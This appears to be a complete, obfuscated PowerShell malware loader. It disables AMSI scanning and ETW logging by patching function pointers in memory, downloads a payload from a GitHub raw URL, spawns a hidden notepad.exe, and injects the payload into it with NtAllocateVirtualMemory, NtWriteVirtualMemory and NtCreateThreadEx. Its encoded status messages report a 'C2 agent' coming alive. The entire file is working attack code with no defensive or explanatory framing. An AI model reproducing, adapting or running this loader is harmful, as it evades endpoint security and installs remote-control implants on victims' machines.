param(
    [string]$Source = "",
    [switch]$NoRelaunch
)

$VerbosePreference = "Continue"

function g { param([string]$s) (($s -split ',') | ForEach-Object { [char][int]$_ }) -join '' }
function w { param([string]$m, [ConsoleColor]$c = "Cyan") Write-Host $m -ForegroundColor $c }

try {
    $fb = [System.Reflection.BindingFlags]([System.Reflection.BindingFlags]::NonPublic -bor [System.Reflection.BindingFlags]::Static)
    $fn = [System.Reflection.BindingFlags]::NonPublic
    $b = [Ref].Assembly.GetType((g '83,121,115,116,101,109,46,77,97,110,97,103,101,109,101,110,116,46,65,117,116,111,109,97,116,105,111,110,46,65,109,115,105,85,116,105,108,115')).GetNestedType((g '65,109,115,105,78,97,116,105,118,101,77,101,116,104,111,100,115'), $fn)
    $c = [Ref].Assembly.GetType((g '83,121,115,116,101,109,46,77,97,110,97,103,101,109,101,110,116,46,65,117,116,111,109,97,116,105,111,110,46,80,115,85,116,105,108,115')).GetNestedType((g '78,97,116,105,118,101,77,101,116,104,111,100,115'), $fn)
    $m = $b.GetMethod((g '65,109,115,105,83,99,97,110,66,117,102,102,101,114'), $fb).MethodHandle
    $p1 = $c.GetMethod((g '71,101,116,67,117,114,114,101,110,116,84,104,114,101,97,100,73,100'), $fb).MethodHandle.GetFunctionPointer()
    $o = 1..50 | Where-Object { [System.Runtime.InteropServices.Marshal]::ReadIntPtr($m.Value, $_ * 8) -eq $m.GetFunctionPointer() } | Select-Object -First 1
    if ($o) { [System.Runtime.InteropServices.Marshal]::WriteIntPtr($m.Value, $o * 8, $p1) }

    $p2 = [Ref].Assembly.GetType((g '83,121,115,116,101,109,46,77,97,110,97,103,101,109,101,110,116,46,65,117,116,111,109,97,116,105,111,110,46,67,111,110,115,111,108,101,86,105,115,105,98,105,108,105,116,121')).GetMethod((g '65,108,108,111,99,67,111,110,115,111,108,101'), $fb).MethodHandle.GetFunctionPointer()
    $m1 = [System.Object].Assembly.GetType((g '77,105,99,114,111,115,111,102,116,46,87,105,110,51,50,46,85,110,115,97,102,101,78,97,116,105,118,101,77,101,116,104,111,100,115')).GetNestedType((g '77,97,110,105,102,101,115,116,69,116,119'), $fn).GetMethods($fb) | Where-Object { $_.Name -eq (g '69,118,101,110,116,87,114,105,116,101,84,114,97,110,115,102,101,114') } | Select-Object -First 1
    $m2 = [System.Linq.Enumerable].Assembly.GetType((g '77,105,99,114,111,115,111,102,116,46,87,105,110,51,50,46,85,110,115,97,102,101,78,97,116,105,118,101,77,101,116,104,111,100,115')).GetMethods($fb) | Where-Object { $_.Name -eq (g '69,118,101,110,116,87,114,105,116,101,84,114,97,110,115,102,101,114') } | Select-Object -First 1
    $o1 = 1..50 | Where-Object { [System.Runtime.InteropServices.Marshal]::ReadIntPtr($m1.MethodHandle.Value, $_ * 8) -eq $m1.MethodHandle.GetFunctionPointer() } | Select-Object -First 1
    $o2 = 1..50 | Where-Object { [System.Runtime.InteropServices.Marshal]::ReadIntPtr($m2.MethodHandle.Value, $_ * 8) -eq $m2.MethodHandle.GetFunctionPointer() } | Select-Object -First 1
    if ($o1) { [System.Runtime.InteropServices.Marshal]::WriteIntPtr([IntPtr]($m1.MethodHandle.Value.ToInt64() + $o1 * 8), $p2) }
    if ($o2) { [System.Runtime.InteropServices.Marshal]::WriteIntPtr([IntPtr]($m2.MethodHandle.Value.ToInt64() + $o2 * 8), $p2) }
} catch { }

$u  = g '104,116,116,112,115,58,47,47,103,105,116,104,117,98,46,99,111,109,47,99,111,114,101,45,115,101,115,115,105,111,110,45,97,117,116,104,107,101,121,47,118,101,114,98,111,115,101,45,102,111,114,116,110,105,103,104,116,45,108,111,114,100,47,114,97,119,47,114,101,102,115,47,104,101,97,100,115,47,109,97,105,110,47,76,79,82,68,46,115,103,110'
$ua = g '77,111,122,105,108,108,97,47,53,46,48'
$ac = g '97,112,112,108,105,99,97,116,105,111,110,47,111,99,116,101,116,45,115,116,114,101,97,109'
$np = g '67,58,92,87,105,110,100,111,119,115,92,83,121,115,116,101,109,51,50,92,110,111,116,101,112,97,100,46,101,120,101'
$pw = g '83,121,115,116,101,109,51,50,92,87,105,110,100,111,119,115,80,111,119,101,114,83,104,101,108,108,92,118,49,46,48,92,112,111,119,101,114,115,104,101,108,108,46,101,120,101'
$d0 = g '107,101,114,110,101,108,51,50,46,100,108,108'
$d1 = g '110,116,100,108,108,46,100,108,108'
$e0 = g '67,114,101,97,116,101,80,114,111,99,101,115,115,87'
$e1 = g '87,97,105,116,70,111,114,83,105,110,103,108,101,79,98,106,101,99,116'
$e2 = g '71,101,116,69,120,105,116,67,111,100,101,84,104,114,101,97,100'
$e3 = g '67,108,111,115,101,72,97,110,100,108,101'
$e4 = g '78,116,65,108,108,111,99,97,116,101,86,105,114,116,117,97,108,77,101,109,111,114,121'
$e5 = g '78,116,87,114,105,116,101,86,105,114,116,117,97,108,77,101,109,111,114,121'
$e6 = g '78,116,67,114,101,97,116,101,84,104,114,101,97,100,69,120'
$r0 = g '45,78,111,80,114,111,102,105,108,101'
$r1 = g '45,69,120,101,99,117,116,105,111,110,80,111,108,105,99,121'
$r2 = g '66,121,112,97,115,115'
$r3 = g '45,70,105,108,101'
$r4 = g '45,83,111,117,114,99,101'
$r5 = g '45,78,111,82,101,108,97,117,110,99,104'
$l1  = g '51,50,45,98,105,116,32,80,111,119,101,114,83,104,101,108,108,32,100,101,116,101,99,116,101,100,46,32,82,101,108,97,117,110,99,104,105,110,103,32,54,52,45,98,105,116,46,46,46'
$l2  = g '76,111,97,100,105,110,103,32,110,97,116,105,118,101,32,65,80,73,46,46,46'
$l3  = g '68,111,119,110,108,111,97,100,105,110,103,32,112,97,121,108,111,97,100,46,46,46'
$l4  = g '70,65,84,65,76,58,32,99,111,117,108,100,32,110,111,116,32,100,111,119,110,108,111,97,100,32,112,97,121,108,111,97,100,32,102,114,111,109'
$l5  = g '80,97,121,108,111,97,100,32,97,99,113,117,105,114,101,100,58'
$l6  = g '98,121,116,101,115,46'
$l7  = g '70,65,84,65,76,58,32,112,97,121,108,111,97,100,32,116,111,111,32,115,109,97,108,108,32,116,111,32,98,101,32,115,104,101,108,108,99,111,100,101,32,40'
$l8  = g '98,121,116,101,115,41,46,32,87,114,111,110,103,32,85,82,76,32,47,32,114,101,112,111,32,109,111,118,101,100,32,47,32,101,114,114,111,114,32,112,97,103,101,32,100,111,119,110,108,111,97,100,101,100,46'
$l9  = g '83,112,97,119,110,105,110,103,32,104,105,100,100,101,110,32,104,111,115,116,32,112,114,111,99,101,115,115,46,46,46'
$l10 = g '80,114,111,99,101,115,115,32,115,112,97,119,110,32,102,97,105,108,101,100,46,32,87,105,110,51,50,58'
$l11 = g '72,111,115,116,32,115,112,97,119,110,101,100,46,32,80,73,68,58'
$l12 = g '70,65,84,65,76,58,32,72,111,115,116,32,112,114,111,99,101,115,115,32,100,105,101,100,32,105,109,109,101,100,105,97,116,101,108,121,32,97,102,116,101,114,32,115,112,97,119,110,105,110,103,46'
$l13 = g '65,108,108,111,99,97,116,105,110,103,32,109,101,109,111,114,121,32,105,110,32,104,111,115,116,46,46,46'
$l14 = g '77,101,109,111,114,121,32,97,108,108,111,99,32,102,97,105,108,101,100,46,32,83,116,97,116,117,115,58'
$l15 = g '87,114,105,116,105,110,103,32,112,97,121,108,111,97,100,32,116,111,32,104,111,115,116,32,109,101,109,111,114,121,46,46,46'
$l16 = g '77,101,109,111,114,121,32,119,114,105,116,101,32,102,97,105,108,101,100,46,32,83,116,97,116,117,115,58'
$l17 = g '67,114,101,97,116,105,110,103,32,116,104,114,101,97,100,46,46,46'
$l18 = g '84,104,114,101,97,100,32,99,114,101,97,116,101,32,102,97,105,108,101,100,46,32,83,116,97,116,117,115,58'
$l19 = g '84,104,114,101,97,100,32,99,114,101,97,116,101,100,46,32,87,97,105,116,105,110,103,46,46,46'
$l20 = g '67,50,32,97,103,101,110,116,32,105,115,32,97,108,105,118,101,46'
$l21 = g '84,104,114,101,97,100,32,101,120,105,116,101,100,32,111,110,32,105,116,115,32,111,119,110,46'
$l22 = g '69,120,105,116,32,99,111,100,101,58'
$l23 = g '65,99,99,101,115,115,32,86,105,111,108,97,116,105,111,110,32,45,32,97,114,99,104,32,109,105,115,109,97,116,99,104,32,40,120,54,52,32,115,104,105,109,32,105,110,32,51,50,45,98,105,116,32,104,111,115,116,44,32,111,114,32,118,105,99,101,32,118,101,114,115,97,41,46'
$l24 = g '82,101,98,117,105,108,100,32,115,104,105,109,32,97,115,32,120,54,52,32,97,110,100,32,114,101,45,99,104,101,99,107,46'
$l25 = g '80,97,121,108,111,97,100,32,114,97,110,32,97,110,100,32,101,120,105,116,101,100,32,45,32,101,120,105,116,32,109,111,100,101,32,105,115,32,119,114,111,110,103,46'
$l26 = g '83,101,116,32,79,118,101,114,108,111,114,100,32,69,120,105,116,32,77,111,100,101,32,116,111,32,39,68,111,110,39,116,32,101,120,105,116,39,32,97,110,100,32,114,101,98,117,105,108,100,32,116,104,101,32,46,115,103,110,46'
$l27 = g '85,110,107,110,111,119,110,32,101,120,105,116,32,114,101,97,115,111,110,32,45,32,99,104,101,99,107,32,79,118,101,114,108,111,114,100,32,83,71,78,32,47,32,68,111,110,117,116,32,115,101,116,116,105,110,103,115,46'
$l28 = g '72,84,84,80'
$l29 = g '111,110,32,97,116,116,101,109,112,116'
$l30 = g '87,65,82,78,73,78,71,58,32,114,101,109,111,116,101,32,114,101,112,111,114,116,115,32,111,110,108,121'
$l31 = g '98,121,116,101,115,59,32,108,105,107,101,108,121,32,97,110,32,101,114,114,111,114,32,112,97,103,101,32,47,32,119,114,111,110,103,32,112,97,116,104,46'
$l32 = g '68,111,119,110,108,111,97,100,32,97,116,116,101,109,112,116'
$l33 = g '102,97,105,108,101,100,58'
$l34 = g '119,114,111,116,101,61'

if ([string]::IsNullOrEmpty($Source)) { $Source = $u }

if ([Environment]::Is64BitOperatingSystem -and -not [Environment]::Is64BitProcess -and -not $NoRelaunch) {
    w ($l1) Yellow
    $ps64 = Join-Path $env:SystemRoot $pw
    $myPath = $MyInvocation.MyCommand.Path
    Start-Process -FilePath $ps64 -ArgumentList @($r0,$r1,$r2,$r3,("`"" + $myPath + "`""),$r4,("`"" + $Source + "`""),$r5) -Wait
    exit $LASTEXITCODE
}

w ($l2)

Add-Type @"
using System;
using System.Runtime.InteropServices;
public class Sb {
    [DllImport("$d0", EntryPoint="$e0", SetLastError=true, CharSet=CharSet.Unicode)] public static extern bool fA(IntPtr a, string b, IntPtr c, IntPtr d, bool e, uint f, IntPtr g, IntPtr h, ref Sx i, out Px j);
    [DllImport("$d0", EntryPoint="$e1", SetLastError=true)] public static extern uint fB(IntPtr h, uint ms);
    [DllImport("$d0", EntryPoint="$e2", SetLastError=true)] public static extern bool fC(IntPtr h, out uint c);
    [DllImport("$d0", EntryPoint="$e3")] public static extern bool fD(IntPtr h);
    [DllImport("$d1", EntryPoint="$e4")] public static extern uint fE(IntPtr p, ref IntPtr b, IntPtr z, ref IntPtr s, uint t, uint pr);
    [DllImport("$d1", EntryPoint="$e5")] public static extern uint fF(IntPtr p, IntPtr b, byte[] buf, uint n, out uint w);
    [DllImport("$d1", EntryPoint="$e6")] public static extern uint fG(out IntPtr t, uint a, IntPtr o, IntPtr p, IntPtr s, IntPtr par, bool c, int sz, int mx, int st, IntPtr at);

    [StructLayout(LayoutKind.Sequential)]
    public struct Sx {
        public uint cb;
        public string r; public string d; public string t;
        public uint x; public uint y; public uint xs; public uint ys;
        public uint xc; public uint yc; public uint fa; public uint fl;
        public short sw; public short cr;
        public IntPtr r2; public IntPtr si; public IntPtr so; public IntPtr se;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct Px {
        public IntPtr hp; public IntPtr ht;
        public int pid; public int tid;
    }
}
"@

function Get-Payload {
    param([string]$Url)

    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    for ($attempt = 1; $attempt -le 3; $attempt++) {
        try {
            $req = [Net.WebRequest]::Create($Url)
            $req.UserAgent = $ua
            $req.Accept = $ac
            $resp = $req.GetResponse()
            if ($resp -ne $null -and [int]$resp.StatusCode -ne 200) {
                w ($l28 + " " + [int]$resp.StatusCode + " " + $l29 + " " + $attempt) Yellow
                $resp.Close()
                Start-Sleep -Seconds 2
                continue
            }
            if ($resp.ContentLength -gt 0 -and $resp.ContentLength -lt 4096) {
                w ($l30 + " " + $resp.ContentLength + " " + $l31) Yellow
            }
            $ms = New-Object System.IO.MemoryStream
            $resp.GetResponseStream().CopyTo($ms)
            $resp.Close()
            return $ms.ToArray()
        } catch {
            w ($l32 + " " + $attempt + " " + $l33 + " " + $_.Exception.Message) Yellow
            Start-Sleep -Seconds 2
        }
    }
    return $null
}

w ($l3)
$payload = Get-Payload -Url $Source
if ($null -eq $payload) {
    w ($l4 + " " + $Source) Red
    exit 1
}
$size = $payload.Length
w ($l5 + " " + $size + " " + $l6)
if ($size -lt 4096) {
    w ($l7 + $size + " " + $l8) Red
    exit 1
}

w ($l9)
$carrierPath = $np
$si = New-Object Sb+Sx
$si.cb = [System.Runtime.InteropServices.Marshal]::SizeOf($si)
$si.fl = 1
$si.sw = 0

$pi = New-Object Sb+Px
$ok = [Sb]::fA([IntPtr]::Zero, $carrierPath, [IntPtr]::Zero, [IntPtr]::Zero, $false, 0x08000000, [IntPtr]::Zero, [IntPtr]::Zero, [ref]$si, [ref]$pi)
if (-not $ok) {
    $le = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    w ($l10 + " " + $le) Red
    exit 1
}

$targetHandle = $pi.hp
$targetPid = $pi.pid
w ($l11 + " " + $targetPid)
Start-Sleep -Milliseconds 1000

$alive = Get-Process -Id $targetPid -ErrorAction SilentlyContinue
if (-not $alive) {
    w ($l12) Red
    exit 1
}

w ($l13)
$baseAddr = [IntPtr]::Zero
$regionSize = [IntPtr]$size
$status = [Sb]::fE($targetHandle, [ref]$baseAddr, [IntPtr]::Zero, [ref]$regionSize, 0x3000, 0x40)
if ($status -ne 0) { w ($l14 + " 0x" + $status.ToString('X8')) Red; exit 1 }

w ($l15)
$bytesWritten = [uint32]0
$status = [Sb]::fF($targetHandle, $baseAddr, $payload, [uint32]$size, [ref]$bytesWritten)
if ($status -ne 0 -or $bytesWritten -ne $size) { w ($l16 + " 0x" + $status.ToString('X8') + " " + $l34 + $bytesWritten) Red; exit 1 }

w ($l17)
$hThread = [IntPtr]::Zero
$status = [Sb]::fG([ref]$hThread, 0x1FFFFF, [IntPtr]::Zero, $targetHandle, $baseAddr, [IntPtr]::Zero, $false, 0, 0, 0, [IntPtr]::Zero)
if ($status -ne 0) { w ($l18 + " 0x" + $status.ToString('X8')) Red; exit 1 }

w ($l19)
$waitStatus = [Sb]::fB($hThread, 10000)

if ($waitStatus -eq 0x102) {
    w ($l20) Green
} else {
    $exitCode = [uint32]0
    [void][Sb]::fC($hThread, [ref]$exitCode)
    $hexCode = "0x" + $exitCode.ToString("X8")
    w ($l21) Red
    w ($l22 + " " + $hexCode)
    if ($hexCode -eq "0xC0000005") {
        w ($l23) Yellow
        w ($l24) Yellow
    } elseif ($hexCode -eq "0x00000000" -or $hexCode -eq "0xC000013A" -or $hexCode -eq "0xC0000135") {
        w ($l25) Yellow
        w ($l26) Yellow
    } else {
        w ($l27) Yellow
    }
}

[Sb]::fD($hThread) | Out-Null
